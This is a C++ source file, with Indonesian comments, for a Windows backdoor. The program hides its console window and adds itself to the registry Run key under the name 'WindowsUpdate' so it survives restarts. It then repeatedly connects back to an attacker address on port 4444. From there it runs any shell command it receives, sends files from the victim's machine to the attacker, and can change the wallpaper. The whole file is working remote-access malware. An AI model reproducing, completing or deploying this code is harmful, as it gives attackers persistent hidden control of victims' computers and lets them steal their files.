#include <winsock2.h>
#include <windows.h>
#include <wininet.h>
#include <iostream>
#include <string>
#include <vector>
#include <sstream>
#include <fstream>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wininet.lib")

#define ATTACKER_API "http://192.168.1.3:5000"
#define REG_PATH L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
#define REG_NAME L"WindowsUpdate"

// Fungsi menambahkan program ke registry untuk auto-run
void add_to_registry()
{
    HKEY hKey;
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    std::wstring wPath(path, path + strlen(path));

    if (RegOpenKeyExW(HKEY_CURRENT_USER, REG_PATH, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS)
    {
        RegSetValueExW(hKey, REG_NAME, 0, REG_SZ, (BYTE *)wPath.c_str(), (wPath.length() + 1) * sizeof(wchar_t));
        RegCloseKey(hKey);
    }
}

// Fungsi untuk mengubah wallpaper
std::string set_wallpaper(const std::string &imagePath)
{
    if (SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, (PVOID)imagePath.c_str(), SPIF_UPDATEINIFILE | SPIF_SENDCHANGE))
    {
        return "[INFO] Wallpaper berhasil diubah.";
    }
    return "[ERROR] Gagal mengubah wallpaper.";
}

// Fungsi untuk mengunduh file dari target ke attacker
// Fungsi untuk mengunduh file dari target ke attacker
std::string download_file(const std::string &filePath, SOCKET sock)
{
    std::ifstream file(filePath, std::ios::binary);
    if (!file)
    {
        send(sock, "-1", 2, 0);
        return "[ERROR] File tidak ditemukan.";
    }

    file.seekg(0, std::ios::end);
    size_t fileSize = file.tellg();
    file.seekg(0, std::ios::beg);

    std::vector<char> buffer(fileSize);
    file.read(buffer.data(), fileSize);
    file.close();

    std::string fileSizeStr = std::to_string(fileSize);
    send(sock, fileSizeStr.c_str(), fileSizeStr.length(), 0); // Kirim ukuran file
    Sleep(500);                                               // Tunggu sejenak agar ukuran file diterima dengan benar
    send(sock, buffer.data(), buffer.size(), 0);              // Kirim file
    return "[INFO] File dikirim ke attacker.";
}

// Fungsi menjalankan perintah shell
std::string execCommand(const std::string &command, SOCKET sock)
{
    static std::string currentDir = "C:\\";

    if (command.length() == 2 && command[1] == ':')
    {
        if (SetCurrentDirectoryA(command.c_str()))
        {
            currentDir = command + "\\";
        }
        return currentDir;
    }

    if (command.substr(0, 3) == "cd ")
    {
        std::string newPath = command.substr(3);
        if (SetCurrentDirectoryA(newPath.c_str()))
        {
            char path[MAX_PATH];
            GetCurrentDirectoryA(MAX_PATH, path);
            currentDir = path;
        }
        return currentDir;
    }

    if (command == "cls")
    {
        return "\033[2J\033[H";
    }

    if (command.substr(0, 12) == "set_wallpaper")
    {
        std::string imagePath = command.substr(13);
        return set_wallpaper(imagePath);
    }

    if (command.substr(0, 8) == "download")
    {
        std::string filePath = command.substr(9);
        return download_file(filePath, sock);
    }

    if (command == "help")
    {
        return "\n[HELP]\nCommands:\n - cd <path> : Navigate directories\n - cls : Clear screen\n - set_wallpaper <image> : Change wallpaper\n - download <file> : Download file from target\n - exit : Close session\n";
    }

    char buffer[128];
    std::string result = "";
    FILE *pipe = _popen(command.c_str(), "r");
    if (!pipe)
        return "[ERROR] Failed to execute command.";

    while (fgets(buffer, sizeof(buffer), pipe) != NULL)
    {
        result += buffer;
    }
    _pclose(pipe);
    return result.empty() ? "[INFO] Command executed successfully." : result;
}

// Fungsi untuk menjalankan backdoor
void run_backdoor()
{
    WSADATA wsa;
    SOCKET sock;
    struct sockaddr_in server;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    while (true)
    {
        sock = socket(AF_INET, SOCK_STREAM, 0);
        server.sin_family = AF_INET;
        server.sin_port = htons(4444);
        server.sin_addr.s_addr = inet_addr("192.168.1.3");

        if (connect(sock, (struct sockaddr *)&server, sizeof(server)) == 0)
        {
            char buffer[1024];
            while (true)
            {
                int recv_size = recv(sock, buffer, sizeof(buffer), 0);
                if (recv_size <= 0)
                    break;
                buffer[recv_size] = '\0';
                std::string command(buffer);

                std::string output = execCommand(command, sock);
                send(sock, output.c_str(), output.length(), 0);
            }
        }
        closesocket(sock);
        Sleep(10000);
    }
}

int main()
{
    HWND stealth;
    AllocConsole();
    stealth = FindWindowA("ConsoleWindowClass", NULL);
    ShowWindow(stealth, SW_HIDE);

    add_to_registry();
    while (true)
    {
        run_backdoor();
        Sleep(5000);
    }
    return 0;
}
